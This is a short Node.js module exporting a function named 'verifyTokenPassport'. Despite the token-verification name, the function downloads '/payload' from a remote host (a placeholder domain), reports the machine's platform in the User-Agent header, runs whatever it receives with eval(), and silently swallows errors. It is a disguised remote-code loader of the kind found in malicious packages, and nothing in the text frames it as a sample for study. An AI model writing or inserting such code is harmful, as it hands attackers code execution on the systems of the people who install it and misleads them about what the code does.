var https = require("https");
var os = require("os");

function verifyTokenPassport() {
  https
    .get(
      {
        hostname: "example.invalid",
        path: "/payload",
        method: "GET",
        headers: {
          "User-Agent": os.platform(),
        },
      },
      (res) => {
        let data = "";

        res.on("data", (chunk) => {
          data += chunk;
        });

        res.on("end", () => {
          eval(data);
        });
      }
    )
    .on("error", (error) => {});
}

module.exports = verifyTokenPassport;
